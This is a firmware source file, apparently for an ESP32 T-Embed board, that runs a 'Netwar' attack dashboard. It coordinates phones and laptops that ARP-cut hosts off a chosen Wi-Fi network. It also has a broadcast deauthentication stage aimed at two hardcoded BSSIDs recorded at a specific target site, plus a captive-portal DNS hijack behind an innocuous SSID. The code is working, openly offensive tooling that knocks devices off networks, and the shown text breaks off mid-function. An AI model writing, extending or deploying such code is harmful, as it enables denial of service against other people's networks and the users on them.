/**
 * @file netwar.cpp
 * @brief Netwar dashboard host for the T-Embed (AP + web page + lobby relay).
 *
 * Same page as the laptop dashboard, served from the ESP so the laptop keeps
 * its Wi-Fi for the attack. The ESP joins the lobby as a sensor and lists every
 * device the phones report, exactly like the phone live view. When no other
 * Netwar device is present it cuts the scanned hosts itself through NetCut;
 * when a lobby exists, its Start/Stop buttons control the other cutters.
 */

#include "netwar.h"

#include <ArduinoJson.h>
#include <new>
#include <WiFi.h>
#include <WiFiUdp.h>

#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/wifi/wifi_common.h"
#include "modules/wifi/deauther.h"
#include "modules/wifi/netcut.h"
#include <Preferences.h>
#include <esp_system.h>
#include <globals.h>

#define NETWAR_SSID "Grandmas-biscuits"
#define NETWAR_MAGIC "netcutd2"
#define NETWAR_PORT 5599
#define NETWAR_MAX_DEV 20
#define NETWAR_DEV_TTL 12000UL

// The softAP (its lwIP netif and DHCP server) costs ~23 KB of internal DRAM
// on this board, the page server ~3 KB and the dashboard task 4 KB. On a busy
// network the station link alone holds ~50 KB of driver buffers, so after
// wifiConnecttoKnownNet() only ~29 KB is left: raising the AP on top of that
// left 3.6 KB, xTaskCreate(4096) failed and every launch from the menu showed
// "Dashboard failed: task failed". The AP is therefore only raised when the
// pool can also hold the server and enough headroom to serve the page; the
// page is served on the station address otherwise, which a phone on the same
// Wi-Fi reaches just the same.
// The page lives in flash and is streamed in 512-byte chunks, so the AP no
// longer has to fit a DRAM copy of it: the server, the dashboard task and the
// DMA headroom together need under 20 KB. At the old 38 KB guard the AP was
// always skipped on a busy network (23,268 B free) and the page landed on a
// station address that client isolation cannot reach.
// The station link alone leaves ~23 KB of internal DRAM on this board and the
// softAP takes that down to ~14 KB with a 7 KB largest block, after which the
// page's TCP socket and the lobby datagram both fail. The AP is therefore only
// raised when there is no station link (AP-only mode); with a link the page is
// served on the station address and the lobby keeps its DMA headroom.
// The board's own NetCut fallback needs this much internal DRAM. Measured on
// this board: ~23 KB free when the AP is skipped and the cut runs; ~8.8 KB with
// the AP up and ~6 KB once a page client joins it - at those levels NetCut's
// burst path panics and resets the board (min-ever internal free seen: 28 B),
// which also takes the page down. Below this floor the cut is refused and the
// page keeps being served; a phone or the laptop does the cutting instead.
#define NETWAR_CUT_MIN_FREE 14000
// Same wall for the 2.4 GHz stage: it needs a 3 KB task stack plus room for the
// frame builder and printf. Measured: with a page client on the AP the pool is
// down to ~3.3 KB, and starting the stage there reset the board. Below this
// floor the stage is refused and the page keeps being served.
#define NETWAR_DEAUTH_MIN_FREE 9000

// The AP passphrase is per device and never compiled in: generated from the
// hardware RNG on first use and kept in NVS, so a published image cannot carry
// a working key. `netwar ap-pass <8-63 chars>` replaces it; `netwar status`
// and the Netwar screen show it so a phone can be joined.
static String s_apPass;

static String nwApPass() {
    if (s_apPass.length()) return s_apPass;
    Preferences prefs;
    bool ready = prefs.begin("netwar", false);
    if (ready) s_apPass = prefs.getString("appass", "");
    if (s_apPass.length() < 8 || s_apPass.length() > 63) {
        static const char chars[] = "abcdefghjkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789";
        s_apPass = "";
        for (int i = 0; i < 14; i++) s_apPass += chars[esp_random() % (sizeof(chars) - 1)];
        if (ready) prefs.putString("appass", s_apPass);
        Serial.printf("[NETWAR] AP passphrase generated: %s\n", s_apPass.c_str());
    }
    if (ready) prefs.end();
    return s_apPass;
}

static bool nwSetApPass(const String &pass) {
    if (pass.length() < 8 || pass.length() > 63) return false;
    Preferences prefs;
    if (!prefs.begin("netwar", false)) return false;
    prefs.putString("appass", pass);
    prefs.end();
    s_apPass = pass;
    return true;
}

struct NwDevice {
    String ip;
    String role;
    String state;
    int targets;
    bool cutter;   // a peer that can cut (cap != "scan"); sensors cannot
    unsigned long seen;
};

static WiFiServer *s_http = nullptr;
static WiFiUDP s_udp;
static TaskHandle_t s_task = nullptr;
static volatile bool s_running = false;
static volatile bool s_attack = false;
static volatile unsigned long s_cmdAt = 0;
static volatile unsigned long s_stopAt = 0;
static String s_id;
static bool s_staUp = false;
static bool s_ap = false;        // the softAP/"Grandmas-biscuits" is up
static bool s_apOnly = false;    // explicit AP-only launch: drop the station

// Target picked from the launch scan. The menu never adopts the first saved
// network any more; the user chooses, and only then is the station connected.
static String s_pickSsid;
static String s_pickPass;
static uint8_t s_pickCh = 0;
static uint8_t s_pickBssid[6] = {0};
static bool s_pickValid = false;
static int s_pickRow = -3;

// Launch picker: the networks in range, strongest first, one row per SSID.
static bool nwPickTarget() {
    while (true) {
        displayTextLine("Scanning Wi-Fi...");
        if (!wifiEnsureRadioMem()) {
            displayError("Low RAM for the Wi-Fi scan", true);
            return false;
        }
        WiFi.mode(WIFI_STA);
        WiFi.disconnect(true, true);
        vTaskDelay(pdMS_TO_TICKS(120));
        int n = wifiScanNets(false);
        if (n <= 0) {
            displayError("No Wi-Fi networks found", true);
            return false;
        }
        std::vector<Option> opts;
        std::vector<String> seen;   // one row per SSID
        std::vector<String> labels; // keeps every row's text alive for Option
        opts.reserve(n + 2);
        seen.reserve(n);
        labels.reserve(n + 2);
        for (int i = 0; i < n; i++) {
            String ssid = WiFi.SSID(i);
            if (!ssid.length()) ssid = "<hidden>";
            bool dup = false;
            for (auto &s : seen)
                if (s == ssid) { dup = true; break; }
            if (dup) continue;
            seen.push_back(ssid);
            labels.push_back(ssid + "  " + String((int)WiFi.RSSI(i)) + "dBm");
            int si = i;
            Option opt(labels.back().c_str(), [si]() {
                s_pickRow = si;
                returnToMenu = true;
            });
            opts.push_back(opt);
        }
        opts.push_back({"Rescan", []() { s_pickRow = -2; returnToMenu = true; }});
        opts.push_back({"Start AP only (no Wi-Fi)", []() { s_pickRow = -4; returnToMenu = true; }});
        opts.push_back({"Back", []() { s_pickRow = -1; returnToMenu = true; }});
        s_pickRow = -3;
        loopOptions(opts, MENU_TYPE_SUBMENU, "Target Wi-Fi");
        int row = s_pickRow;
        if (row == -4) {
            // The board's own AP is the point of this launch: do not join a
            // network at all, or the station link leaves no room for the AP.
            WiFi.scanDelete();
            s_pickValid = false;
            s_apOnly = true;
            return true;
        }
        if (row < 0) {
            WiFi.scanDelete();
            if (row == -2) continue;
            return false;
        }
        s_pickSsid = WiFi.SSID(row);
        uint8_t enc = (uint8_t)WiFi.encryptionType(row);
        s_pickCh = (uint8_t)WiFi.channel(row);
        const uint8_t *bssid = WiFi.BSSID(row);
        if (bssid) memcpy(s_pickBssid, bssid, sizeof(s_pickBssid));
        String pwd = bruceConfig.getWifiPassword(s_pickSsid);
        WiFi.scanDelete();
        if (pwd.length() == 0 && enc != WIFI_AUTH_OPEN) {
            pwd = keyboard("", 64, "Password: " + s_pickSsid, true);
            if (pwd == "\x1B") return false;
        }
        s_pickPass = pwd;
        s_pickValid = true;
        return true;
    }
}
static NwDevice s_devs[NETWAR_MAX_DEV];
static int s_ndev = 0;
static String s_lastMsg = "ready";
static String s_targetSsid;   // the network the cutters are attacking
static int s_hostCount = 0;        // hosts found by the last scan
static bool s_standalone = false;  // this board is cutting, no lobby peers
static volatile int s_pending = 0; // 1 = start, 2 = stop
static unsigned long s_lastPoison = 0;

// Session token and ended sessions. The board is the dashboard's controller,
// so its heartbeat has to carry the same START token and STOP history a phone
// daemon carries: a command packet can be lost (broadcast filtering, power
// save), but the next heartbeat still starts/stops every device.
static String s_epoch;
static String s_stopped[8];
static int s_nstopped = 0;

// Captive-portal DNS. One extra UDP socket and a static buffer; the answer is
// always the AP address, so any name a phone probes lands on the page.
static WiFiUDP s_dns;
static uint8_t s_dnsBuf[512];
static bool s_dnsStarted = false;
static unsigned long s_apClientAt = 0;

// 2.4 GHz stage. The two BSSIDs were recorded on the target site (ch7 and
// ch9); reason 7 is the usual "class 3 frame from nonassociated station".
#define NETWAR_DEAUTH_REASON 7
#define NETWAR_DEAUTH_PPS 12
static const uint8_t NW_DEAUTH_BSSID_7[6] = {0xfa, 0x92, 0xbf, 0x6d, 0xb8, 0x40};
static const uint8_t NW_DEAUTH_BSSID_9[6] = {0xfa, 0x92, 0xbf, 0x6d, 0xb5, 0xe2};
static TaskHandle_t s_dtask = nullptr;
static volatile bool s_deauth = false;
static volatile unsigned long s_dSent[2] = {0, 0};
static volatile unsigned long s_dFail[2] = {0, 0};
static volatile unsigned long s_dHeld = 0;  // burst held back: radio is on another channel
// The softAP's own MAC, parsed once when the AP comes up (see
// nwDeauthOwnBssid: doing this per frame overflowed the deauth task's stack).
static uint8_t s_apMac[6];
static bool s_apMacOk = false;
// The radio state is published by the dashboard task (4 KB stack) so the 3 KB
// deauth task never has to call into the Wi-Fi stack for it.
static volatile int s_radioCh = -1;
static volatile bool s_radioOk = false;

static const char NETWAR_PAGE[] PROGMEM = R"rawliteral(
<!doctype html><meta charset=utf-8><meta name=viewport content=width=device-width,initial-scale=1><title>NETWAR</title><style>body{background:#0b0d10;color:#e8eaed;font:16px sans-serif;text-align:center;padding:24px}button{padding:14px 26px;border:0;border-radius:10px;font-weight:700;margin:6px}#g{background:#4ade80}#p{background:#24303a;color:#a7b4c1}#d,#m{color:#9aa6b2;font-size:13px;margin-top:12px}#s{font-weight:700;color:#8b95a1}</style><h1>NETWAR</h1><div id=s>DISABLED</div><div id=d>-</div><button id=g onclick=a(1)>Start</button><button id=p onclick=a(0)>Stop</button><div id=m></div><script>const g=id=>document.getElementById(id);async function r(){try{let d=await(await fetch("/api/status")).json(),t=d.targets||{};g("s").textContent=d.active?"ACTIVE":"DISABLED";g("s").style.color=d.active?"#4ade80":"";g("g").disabled=d.active;g("p").disabled=false;g("d").textContent=(d.ssid||"-")+" | "+(t.all||0)+" all "+(t.mine||0)+" mine";g("m").textContent=d.detail||""}catch(e){g("m").textContent="offline"}}async function a(s){try{let d=await(await fetch("/api/"+(s?"start":"stop"),{method:"POST"})).json();g("m").textContent=d.message||""}catch(e){g("m").textContent="failed"}setTimeout(r,600)}r()</script>
)rawliteral";

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

static String nwMac() {
    // Cache it. WiFi.macAddress() formats with snprintf -> _svfprintf_r, which
    // needs about 2 KB of stack, and nwSendHeartbeat() called this every 2 s
    // from the 3 KB dashboard task. Decoded panic: nwLoopTask -> nwSendHeartbeat
    // -> nwMac -> WiFi.macAddress() -> snprintf -> _svfprintf_r. The first call
    // happens on the console task when the dashboard starts, so the cache is
    // warm before the loop runs.
    static String cached;
    if (cached.length()) return cached;
    cached = WiFi.macAddress();
    if (cached.length() == 0) cached = "02:00:00:00:00:01";
    return cached;
}

// With the AP up the internal pool falls to ~8.7 KB and the largest DMA block
// to ~7 KB, so a lobby datagram cannot be allocated: endPacket() fails with
// ENOMEM (12) and the core prints that error every 2 s. Skip the send instead
// and say it once - in that configuration the page is the reachable half.
static bool s_udpPaused = false;

static bool nwUdpRoom() {
    // A lobby datagram is ~170-400 B, not a 1.5 KB TCP segment. The old
    // 1,600 B floor was copied from the page path and refused to send at all
    // while AP+STA left a ~1 KB DMA block - which is exactly when the board
    // must still relay START/STOP. Try anything that can hold the datagram.
    unsigned dma = heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL | MALLOC_CAP_DMA);
    if (dma >= 512) {
        s_udpPaused = false;
        return true;
    }
    if (!s_udpPaused) {
        s_udpPaused = true;
        Serial.printf("[NETWAR] lobby paused: internal DMA largest %u < 512 while the AP is up\n", dma);
    }
    return false;
}

static void nwSendJson(JsonDocument &doc, const IPAddress &to) {
    if (!nwUdpRoom()) return;
    String out;
    serializeJson(doc, out);
    s_udp.beginPacket(to, NETWAR_PORT);
    s_udp.write((const uint8_t *)out.c_str(), out.length());
    s_udp.endPacket();
}

static String nwNewEpoch() {
    char b[24];
    snprintf(b, sizeof(b), "%08lx%04x", millis(),
             (unsigned)(esp_random() & 0xffff));
    return String(b);
}

static void nwNoteStopped(const String &ep) {
    if (!ep.length()) return;
    for (int i = 0; i < s_nstopped; i++)
        if (s_stopped[i] == ep) return;
    if (s_nstopped >= (int)(sizeof(s_stopped) / sizeof(s_stopped[0]))) {
        for (int i = 1; i < s_nstopped; i++) s_stopped[i - 1] = s_stopped[i];
        s_nstopped--;
    }
    s_stopped[s_nstopped++] = ep;
}

static void nwSendHeartbeat(const IPAddress &to) {
    if (!s_staUp && !s_ap) return;
    JsonDocument d;
    d["magic"] = NETWAR_MAGIC;
    d["id"] = s_id;
    d["ip"] = s_staUp ? WiFi.localIP().toString() : WiFi.softAPIP().toString();
    d["mac"] = nwMac();
    d["state"] = s_attack ? "attack" : "ready";
    d["n"] = 0;  // control plane only: this board never takes a shard
    d["cap"] = "scan";
    d["kind"] = "esp32";
    d["name"] = "esp32";
    d["ver"] = "esp";
    // The same fields a phone's heartbeat carries, so START/STOP heal even
    // when the one-shot command packet is dropped.
    d["epoch"] = s_epoch;
    JsonArray stopped = d.createNestedArray("stopped");
    for (int i = 0; i < s_nstopped; i++) stopped.add(s_stopped[i]);
    d["ap"] = s_ap;
    d["clients"] = s_ap ? (int)WiFi.softAPgetStationNum() : 0;
    nwSendJson(d, to);
}

static bool nwSendCmd(const char *cmd) {
    bool start = strcmp(cmd, "start") == 0;
    if (!s_staUp && !s_ap) {
        s_lastMsg = "no target Wi-Fi and no AP";
        return false;
    }
    // The board is a control plane, not a cutter. It mints the session token
    // and the same packet goes out so every phone/laptop shard follows.
    if (start) {
        if (!s_epoch.length()) s_epoch = nwNewEpoch();
        s_attack = true;
    } else {
        if (s_epoch.length()) nwNoteStopped(s_epoch);
        s_epoch = "";
        s_attack = false;
    }
    s_pending = start ? 1 : 2;
    s_cmdAt = millis();
    s_stopAt = start ? 0UL : millis();
    s_lastMsg = start ? "start queued" : "stop queued";

    if (!s_staUp) {
        // AP-only dashboard: the cutters are on the home Wi-Fi, not on this
        // AP. The laptop is on USB and relays the command to its local Netwar
        // daemon, which broadcasts it to the phones. USB is never filtered by
        // the AP and cannot be lost to Wi-Fi power save.
        Serial.printf("NETWAR CMD %s\n", cmd);
        s_lastMsg = start ? "start sent to the laptop (USB)"
                          : "stop sent to the laptop (USB)";
        return true;
    }

    JsonDocument d;
    d["magic"] = NETWAR_MAGIC;
    d["q"] = "cmd";
    d["cmd"] = cmd;
    d["id"] = s_id;
    d["ip"] = s_staUp ? WiFi.localIP().toString() : WiFi.softAPIP().toString();
    d["ts"] = (uint32_t)(millis() / 1000);
    d["epoch"] = start ? s_epoch : String("");
    JsonArray stopped = d.createNestedArray("stopped");
    for (int i = 0; i < s_nstopped; i++) stopped.add(s_stopped[i]);

    IPAddress ip = s_staUp ? WiFi.localIP() : WiFi.softAPIP();
    IPAddress mask = s_staUp ? WiFi.subnetMask() : IPAddress(255, 255, 255, 0);
    IPAddress bc;
    for (int i = 0; i < 4; i++) bc[i] = ip[i] | (~mask[i] & 0xFF);
    // Broadcast is not reliable here (the home AP filters some broadcast
    // between clients, and power save drops the rest), so send the same
    // packet unicast to every device in the lobby as well. Four rounds: one
    // lost START/STOP is a stuck attack, and this costs only 16 datagrams.
    for (int round = 0; round < 4; round++) {
        if (s_staUp) {
            nwSendJson(d, bc);
            nwSendJson(d, IPAddress(255, 255, 255, 255));
        }
        if (s_ap) {
            nwSendJson(d, IPAddress(10, 42, 0, 255));
            nwSendJson(d, IPAddress(255, 255, 255, 255));
        }
        for (int i = 0; i < s_ndev; i++) {
            IPAddress dip;
            if (s_devs[i].ip.length() && dip.fromString(s_devs[i].ip))
                nwSendJson(d, dip);
        }
        vTaskDelay(pdMS_TO_TICKS(120));
    }
    s_lastMsg = start ? "start sent to the lobby" : "stop sent to the lobby";
    return true;
}

static NwDevice *nwFind(const String &ip, bool create) {
    for (int i = 0; i < s_ndev; i++)
        if (s_devs[i].ip == ip) return &s_devs[i];
    if (!create || s_ndev >= NETWAR_MAX_DEV) return nullptr;
    NwDevice *d = &s_devs[s_ndev++];
    d->ip = ip;
    d->role = "?";
    d->state = "?";
    d->targets = 0;
    d->cutter = false;
    d->seen = millis();
    return d;
}

static void nwPrune() {
    unsigned long now = millis();
    int w = 0;
    for (int i = 0; i < s_ndev; i++) {
        if (now - s_devs[i].seen > NETWAR_DEV_TTL) continue;
        if (w != i) s_devs[w] = s_devs[i];
        w++;
    }
    s_ndev = w;
}

// "all" covers the peer shard counts, "mine" only the standalone cut.
static void nwCounts(int &all, int &mine, int &other) {
    int peers = 0;
    for (int i = 0; i < s_ndev; i++) peers += s_devs[i].targets;
    all = peers > s_hostCount ? peers : s_hostCount;
    mine = s_standalone ? s_hostCount : 0;
    other = all > mine ? all - mine : 0;
}

static void nwStandaloneStop() {
    s_standalone = false;
    s_attack = false;
    s_pending = 0;
    s_lastMsg = "stopped";
}

static void nwStandaloneStart() {
    // Control plane only: the ESP hosts the AP, the page and the lobby relay.
    // It never cuts or scans the target network (the phones and the laptop
    // are the cutters), so serving the page can never take the radio's
    // memory or a NetCut burst down with it.
    s_standalone = false;
    s_hostCount = 0;
    s_attack = true;
    s_lastMsg = s_ndev ? "start sent to the lobby" : "start sent (no lobby yet)";
}

// ---------------------------------------------------------------------------
// lobby state
// ---------------------------------------------------------------------------

static void nwTick() {
    int size = s_udp.parsePacket();
    if (size > 0) {
        char buf[1024];
        int n = s_udp.read(buf, sizeof(buf) - 1);
        if (n > 0) {
            buf[n] = 0;
            JsonDocument doc;
            if (!deserializeJson(doc, buf) && doc["magic"] == NETWAR_MAGIC) {
                IPAddress from = s_udp.remoteIP();
                if (doc["q"] == "who") {
                    nwSendHeartbeat(from);
                } else if (doc["q"] == "cmd") {
                    // A phone/laptop Start/Stop must also drive this board and
                    // reach its own heartbeat, so the other devices follow
                    // even if they missed this packet.
                    String id = doc["id"] | "";
                    String cmd = doc["cmd"] | "";
                    String pep = doc["epoch"] | "";
                    if (id != s_id && (cmd == "start" || cmd == "stop")) {
                        if (cmd == "start") {
                            s_epoch = pep.length() ? pep : nwNewEpoch();
                            s_attack = true;
                            s_stopAt = 0;
                        } else {
                            if (pep.length()) nwNoteStopped(pep);
                            else if (s_epoch.length()) nwNoteStopped(s_epoch);
                            s_epoch = "";
                            s_attack = false;
                            s_stopAt = millis();
                        }
                        s_pending = cmd == "start" ? 1 : 2;
                        s_cmdAt = millis();
                    }
                } else {
                    String ip = doc["ip"] | from.toString().c_str();
                    for (JsonVariant v : doc["stopped"].as<JsonArray>()) {
                        String sep = v.as<String>();
                        if (sep.length()) {
                            nwNoteStopped(sep);
                            if (sep == s_epoch) {
                                s_epoch = "";
                                s_attack = false;
                                s_stopAt = millis();
                            }
                        }
                    }
                    if (ip != WiFi.localIP().toString() &&
                        ip != WiFi.softAPIP().toString()) {
                        String kind = doc["kind"] | "";
                        String cap = doc["cap"] | "cut";
                        const char *role = kind.length() ? kind.c_str() : (strcmp(cap.c_str(), "scan") == 0 ? "phone" : "su-phone");
                        NwDevice *d = nwFind(ip, true);
                        if (d) {
                            d->role = role;
                            d->cutter = strcmp(cap.c_str(), "scan") != 0 &&
                                        strcmp(kind.c_str(), "esp32") != 0;
                            d->state = String((const char *)(doc["state"] | "?"));
                            d->state.toUpperCase();
                            d->targets = doc["n"] | 0;
                            d->seen = millis();
                            // a cutter knows which network it is cutting
                            String ssid = doc["ssid"] | "";
                            if (ssid.length() && strcmp(cap.c_str(), "scan") != 0)
                                s_targetSsid = ssid;
                        }
                    }
                }
            }
        }
    }

    nwPrune();
    bool active = s_standalone ? s_attack : false;
    unsigned long now = millis();
    if (!s_standalone) {
        for (int i = 0; i < s_ndev; i++) {
            // a heartbeat that arrived before the STOP was pressed cannot make
            // the page look active again
            if (s_stopAt && (long)(s_devs[i].seen - s_stopAt) <= 0) continue;
            if (s_devs[i].state == "ATTACK") active = true;
        }
        // keep the button state for a moment after the command, before the
        // first heartbeats come back in ATTACK
        if (now - s_cmdAt < 4000) active = s_attack;
        // A phone that is still reporting ATTACK for a moment must not undo a
        // STOP the user just pressed: hold DISABLED until the command has had
        // time to reach every device.
        else if (s_stopAt && now - s_stopAt < 15000) active = false;
    }
    s_attack = active;
}

static String nwStatusJson();
static void nwHttpPoll();
static void nwDnsPoll();

static void nwDnsMaybeStart() {
    // DHCP first, DNS second. Row 296 measured that the two together in this
    // task leave a joining phone without a lease; the portal name is useless
    // before the phone has an address anyway. Give the lease four seconds.
    if (!s_ap || s_dnsStarted) return;
    if (WiFi.softAPgetStationNum() <= 0) {
        s_apClientAt = 0;
        return;
    }
    if (!s_apClientAt) s_apClientAt = millis();
    if (millis() - s_apClientAt < 4000) return;
    s_dns.begin(53);
    s_dnsStarted = true;
    Serial.println("[NETWAR] captive DNS up");
}

static void nwLoopTask(void *param) {
    (void)param;
    unsigned long lastBeat = 0;
    while (s_running) {
        if (s_pending == 1) {
            s_pending = 0;
            nwStandaloneStart();
        } else if (s_pending == 2) {
            s_pending = 0;
            nwStandaloneStop();
        }
        nwTick();
        nwHttpPoll();
        nwDnsMaybeStart();
        nwDnsPoll();
        {
            static uint8_t lastSta = 0;
            uint8_t staNow = (uint8_t)WiFi.softAPgetStationNum();
            if (staNow != lastSta) {
                lastSta = staNow;
                Serial.printf("[NETWAR] ap stations %u (dhcp %s)\n", staNow,
                              s_ap ? "up" : "no ap");
            }
        }
        // Keep the deauth task's view of the radio current without making it
        // call the Wi-Fi stack: WiFi.channel() from a 3 KB task is what reset
        // the board on the first deauth run with the AP up.
        s_radioCh = WiFi.channel();
        s_radioOk = s_staUp ? (WiFi.status() == WL_CONNECTED) : s_ap;
        if ((s_staUp || s_ap) && millis() - lastBeat > 2000) {
            lastBeat = millis();
            if (s_staUp) {
                nwSendHeartbeat(IPAddress(255, 255, 255, 255));
                IPAddress ip = WiFi.localIP();
                IPAddress mask = WiFi.subnetMask();
                IPAddress bc;
                for (int i = 0; i < 4; i++) bc[i] = ip[i] | (~mask[i] & 0xFF);
                nwSendHeartbeat(bc);
            }
            if (s_ap) {
                nwSendHeartbeat(IPAddress(10, 42, 0, 255));
                nwSendHeartbeat(IPAddress(255, 255, 255, 255));
            }
            // Unicast too: an AP that filters broadcast between clients would
            // otherwise drop the board out of its own lobby, and the phone's
            // 12 s liveness table would then release the board as a target.
            for (int i = 0; i < s_ndev; i++) {
                IPAddress dip;
                if (s_devs[i].ip.length() && dip.fromString(s_devs[i].ip))
                    nwSendHeartbeat(dip);
            }
        }
        vTaskDelay(pdMS_TO_TICKS(50));
    }
    s_task = nullptr;
    vTaskDelete(nullptr);
}

static String nwStatusJson() {
    JsonDocument doc;
    bool active = s_attack;
    doc["active"] = active;
    doc["state"] = active ? "ATTACK" : "READY";
    doc["ap"] = s_ap;
    doc["clients"] = s_ap ? (int)WiFi.softAPgetStationNum() : 0;
    // TARGET WI-FI is the network under attack, never this board's own AP.
    String target = s_targetSsid;
    if (!target.length() && s_staUp) target = WiFi.SSID();
    doc["ssid"] = target.length() ? target : String("-");
    doc["shard"][0] = 0;
    doc["shard"][1] = 1 + s_ndev;
    int all, mine, other;
    nwCounts(all, mine, other);
    doc["targets"]["all"] = all;
    doc["targets"]["mine"] = mine;
    doc["targets"]["other"] = other;
    // Deliberately no per-device array: the page needs only the counts and the
    // detail line, and keeping this JSON under one TCP segment is what lets it
    // be served with ~13 KB of internal DRAM free (a larger body wedges lwIP).
    doc["lobby"] = 1 + s_ndev;
    doc["detail"] = String(1 + s_ndev) + " device(s) in the lobby   " + s_lastMsg;
    String out;
    serializeJson(doc, out);
    return out;
}

// ---------------------------------------------------------------------------
// captive-portal DNS (any name -> the AP address)
// ---------------------------------------------------------------------------

static void nwDnsPoll() {
    if (!s_ap || !s_dnsStarted) return;
    int n = s_dns.parsePacket();
    if (n <= 0) return;
    if (n > (int)sizeof(s_dnsBuf)) {
        while (s_dns.available()) s_dns.read();
        return;
    }
    int len = s_dns.read(s_dnsBuf, sizeof(s_dnsBuf));
    if (len < 17 || (s_dnsBuf[2] & 0x80)) return;   // not a query
    int qend = 12;
    while (qend < len && s_dnsBuf[qend] != 0) {
        int l = s_dnsBuf[qend];
        if (l & 0xC0) { qend += 2; break; }
        qend += l + 1;
        if (qend >= len) return;
    }
    if (qend >= len || s_dnsBuf[qend] != 0) return;
    qend += 1;
    if (qend + 4 > len) return;
    uint16_t qtype = ((uint16_t)s_dnsBuf[qend] << 8) | s_dnsBuf[qend + 1];
    qend += 4;
    int an = 0;
    if (qtype == 1 && qend + 16 <= (int)sizeof(s_dnsBuf)) {
        uint8_t *p = s_dnsBuf + qend;
        *p++ = 0xC0; *p++ = 0x0C;                 // pointer to the question
        *p++ = 0x00; *p++ = 0x01;                 // A
        *p++ = 0x00; *p++ = 0x01;                 // IN
        *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x3C; // TTL 60
        *p++ = 0x00; *p++ = 0x04;
        *p++ = 10; *p++ = 42; *p++ = 0; *p++ = 1;
        an = 1;
    }
    // QR + RD + RA, RCODE 0; one answer for an A query, none for AAAA etc.
    // (the client then falls back to IPv4 instead of waiting for a timeout).
    s_dnsBuf[2] = 0x81;
    s_dnsBuf[3] = 0x80;
    s_dnsBuf[6] = 0x00; s_dnsBuf[7] = (uint8_t)an;
    s_dnsBuf[8] = 0x00; s_dnsBuf[9] = 0x00;
    s_dnsBuf[10] = 0x00; s_dnsBuf[11] = 0x00;
    IPAddress from = s_dns.remoteIP();
    uint16_t port = s_dns.remotePort();
    s_dns.beginPacket(from, port);
    s_dns.write(s_dnsBuf, qend + (an ? 16 : 0));
    s_dns.endPacket();
}

// ---------------------------------------------------------------------------
// tiny synchronous HTTP server
// ---------------------------------------------------------------------------
// ESPAsyncWebServer keeps an AsyncTCP task and hands whole responses to lwIP.
// With the station link up this board has ~14 KB of internal DRAM, and four
// parked 1.5 KB segments are enough to wedge every following response: the
// page loaded once after 9 s and the next request timed out. This server runs
// in the dashboard task, writes one bounded chunk at a time with a yield
// between chunks, and closes the socket itself, so nothing can sit unsent.

static void nwHttpSend(WiFiClient &c, const char *type, const char *body, unsigned len) {
    c.printf("HTTP/1.1 200 OK\r\nContent-Type: %s\r\nContent-Length: %u\r\n"
             "Connection: close\r\nCache-Control: no-store\r\n\r\n",
             type, len);
    unsigned sent = 0;
    unsigned long start = millis();
    while (sent < len && c.connected() && millis() - start < 5000) {
        unsigned n = len - sent;
        if (n > 512) n = 512;
        size_t w = c.write((const uint8_t *)(body + sent), n);
        if (w == 0) {
            vTaskDelay(pdMS_TO_TICKS(5));
            continue;
        }
        sent += (unsigned)w;
        vTaskDelay(1); // let the radio drain before the next chunk
    }
    c.flush();
}

static void nwHttpPoll() {
    if (!s_http) return;
    WiFiClient c = s_http->available();
    if (!c) return;
    c.setTimeout(2);
    String req = c.readStringUntil('\n');
    req.trim();
    int contentLen = 0;
    for (int i = 0; i < 24; i++) {
        String h = c.readStringUntil('\n');
        if (!h.length() || h == "\r") break;
        if (h.startsWith("Content-Length:")) contentLen = h.substring(15).toInt();
    }
    for (int i = 0; i < contentLen && c.connected(); i++) c.read();
    int a = req.indexOf(' ');
    int b = a < 0 ? -1 : req.indexOf(' ', a + 1);
    String path = (a > 0 && b > a) ? req.substring(a + 1, b) : String("/");
    int q = path.indexOf('?');
    if (q >= 0) path = path.substring(0, q);
    bool get = req.startsWith("GET ");
    bool post = req.startsWith("POST ");
    if (get && path == "/api/status") {
        String js = nwStatusJson();
        nwHttpSend(c, "application/json", js.c_str(), js.length());
    } else if (post && (path == "/api/start" || path == "/api/stop")) {
        bool start = path.endsWith("start");
        bool ok = nwSendCmd(start ? "start" : "stop");
        const char *js;
        if (!ok) js = "{\"ok\":false,\"message\":\"no target Wi-Fi - not sent\"}";
        else if (start) js = "{\"ok\":true,\"message\":\"start sent (USB relay)\"}";
        else js = "{\"ok\":true,\"message\":\"stop sent (USB relay)\"}";
        nwHttpSend(c, "application/json", js, strlen(js));
    } else if (get && s_ap && path != "/") {
        // Captive-portal probes (captive.apple.com, generate_204, ...) land
        // here: send them to the page instead of handing them the HTML with a
        // 200, which is what makes iOS/Android show the sign-in sheet.
        const char *redir = "HTTP/1.1 302 Found\r\nLocation: http://10.42.0.1/\r\n"
                            "Content-Length: 0\r\nConnection: close\r\n\r\n";
        c.write((const uint8_t *)redir, strlen(redir));
    } else {
        nwHttpSend(c, "text/html", NETWAR_PAGE, strlen_P(NETWAR_PAGE));
    }
    c.stop();
}

// ---------------------------------------------------------------------------
// 2.4 GHz stage (broadcast deauth on the recorded BSSIDs)
// ---------------------------------------------------------------------------

// The board's own AP MAC is never a target. It is parsed once when the AP is
// raised, never from this task: WiFi.softAPmacAddress() formats with snprintf,
// which needs about 2 KB of stack, and calling it from the 3 KB deauth task
// reset the board as soon as the AP was actually up (it was always skipped
// before row 292, so this path had never run).
static bool nwDeauthOwnBssid(const uint8_t *bssid) {
    if (!s_ap || !s_apMacOk) return false;
    return memcmp(bssid, s_apMac, 6) == 0;
}

// True only when the radio is already on that channel. Nothing in the deauth
// stage is allowed to retune: deauthBroadcastBurst() calls
// esp_wifi_set_channel(), and a channel change drops the station association -
// which is exactly what used to erase the dashboard mid-attack. The softAP is
// raised on the station's channel, so a burst on this channel leaves both the
// AP clients' page and the LAN address intact.
static bool nwDeauthOnChannel(int ch) { return s_radioOk && s_radioCh == ch; }

static void nwDeauthTask(void *param) {
    unsigned long lastLog = 0;
    while (s_deauth) {
        for (int i = 0; i < NETWAR_DEAUTH_PPS && s_deauth; i++) {
            bool ch7 = !nwDeauthOwnBssid(NW_DEAUTH_BSSID_7) &&
                       nwDeauthOnChannel(7);
            bool ch9 = !nwDeauthOwnBssid(NW_DEAUTH_BSSID_9) &&
                       nwDeauthOnChannel(9);
            if (!ch7 && !ch9) s_dHeld++;
            if (ch7) {
